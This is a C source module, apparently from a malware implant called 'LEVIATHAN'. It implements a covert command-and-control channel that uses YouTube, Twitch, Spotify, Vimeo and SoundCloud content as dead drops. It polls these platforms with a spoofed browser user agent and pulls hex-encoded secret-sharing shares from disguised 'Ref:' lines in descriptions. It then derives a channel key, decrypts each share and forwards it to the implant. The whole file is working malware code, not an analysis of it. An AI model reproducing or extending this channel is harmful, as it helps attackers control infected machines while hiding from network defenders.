/*
 * LEVIATHAN — STREAMING/CONTENT C2 CHANNEL
 *
 * Uses streaming and content platforms as C2 dead drops.
 * Comments on YouTube/Twitch, playlist descriptions on Spotify,
 * and video metadata on Vimeo carry the steganographic payload.
 *
 * Why it works:
 *   - Comment sections are massive, varied, and unmoderated at scale
 *   - Music metadata (BPM, key, genre tags) can encode data naturally
 *   - Video descriptions support arbitrary text
 *   - All traffic is HTTPS to well-known domains
 *   - API rate limits are generous for public content
 *
 * Platforms (all clearnet HTTPS):
 *   - YouTube (www.youtube.com — video descriptions)
 *   - Twitch (api.twitch.tv — clip metadata)
 *   - Spotify (api.spotify.com — playlist descriptions)
 *   - Vimeo (api.vimeo.com — video metadata)
 *   - SoundCloud (api.soundcloud.com — track descriptions)
 *
 * Steganographic method: "tempo tag" encoding
 *   Spotify playlist descriptions and YouTube video descriptions
 *   contain a line like: "Tempo: 174 BPM. Key: Am. Ref: a7f3b2..."
 *   The "Ref" field contains the SSS share in hex.
 */

#include "c2_puremath.h"
#include <ctype.h>

typedef struct {
    const wchar_t *host;
    const wchar_t *path;
} StreamPlatform;

static const StreamPlatform stream_platforms[] = {
    { L"www.youtube.com",
      L"/watch?v=VIDEO_ID" },
    { L"api.twitch.tv",
      L"/helix/clips?broadcaster_id=CHANNEL_ID" },
    { L"api.spotify.com",
      L"/v1/playlists/PLAYLIST_ID" },
    { L"api.vimeo.com",
      L"/videos/VIDEO_ID" },
    { L"api.soundcloud.com",
      L"/tracks/TRACK_ID" }
};
#define STREAM_COUNT (sizeof(stream_platforms) / sizeof(stream_platforms[0]))

/* ═══════ Ref Field Extraction ═══════ */

static u32 extract_ref(const u8 *data, u32 len, u8 *out, u32 out_max) {
    const char needle[] = "Ref:";
    u32 i = 0;
    u32 out_pos = 0;

    while (i + 4 < len) {
        if (tolower(data[i]) == 'r' && tolower(data[i+1]) == 'e' &&
            tolower(data[i+2]) == 'f' && data[i+3] == ':') {
            i += 4;

            while (i < len && (data[i] == ' ' || data[i] == '\t')) i++;

            u8 hi = 0;
            int have_hi = 0;
            while (i < len && out_pos < out_max) {
                u8 c = data[i];
                if (c == '"' || c == '<' || c == '\n' || c == '\r' ||
                    c == ',' || c == '}') break;
                i++;

                u8 val;
                if (c >= '0' && c <= '9') val = c - '0';
                else if (c >= 'a' && c <= 'f') val = c - 'a' + 10;
                else if (c >= 'A' && c <= 'F') val = c - 'A' + 10;
                else continue;

                if (!have_hi) { hi = val; have_hi = 1; }
                else { out[out_pos++] = (hi << 4) | val; have_hi = 0; }
            }
            break;
        }
        i++;
    }

    return out_pos;
}

/* ═══════ Streaming Fetch ═══════ */

void c2_streaming_fetch(void) {
    u32 plat_idx = (u32)(g_state.tick_count % STREAM_COUNT);
    const StreamPlatform *plat = &stream_platforms[plat_idx];

    u8 response[C2_MAX_PAYLOAD];
    u32 resp_len = pm_http_get(plat->host, plat->path,
                               L"Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                               L"AppleWebKit/537.36 (KHTML, like Gecko) "
                               L"Chrome/120.0.0.0 Safari/537.36",
                               response, sizeof(response));

    if (resp_len == 0) return;

    u8 raw_share[256];
    u32 share_len = extract_ref(response, resp_len,
                                raw_share, sizeof(raw_share));

    if (share_len == 0) return;

    u8 ch_key[32];
    u8 kdf_input[33];
    memcpy(kdf_input, g_state.master_key, 32);
    kdf_input[32] = (u8)CH_STREAMING;
    static const u8 stream_id = (u8)CH_STREAMING;
    pm_kdf(kdf_input, 33, (const u8*)"chkey", 5,
           &stream_id, 1, ch_key, 32);

    u64 nonce = g_state.tick_count;
    pm_stream_xor(raw_share, share_len, ch_key, 32, nonce);

    c2_sss_process_share((u8)CH_STREAMING, raw_share, share_len);

    memset(raw_share, 0, sizeof(raw_share));
    memset(ch_key, 0, sizeof(ch_key));
}
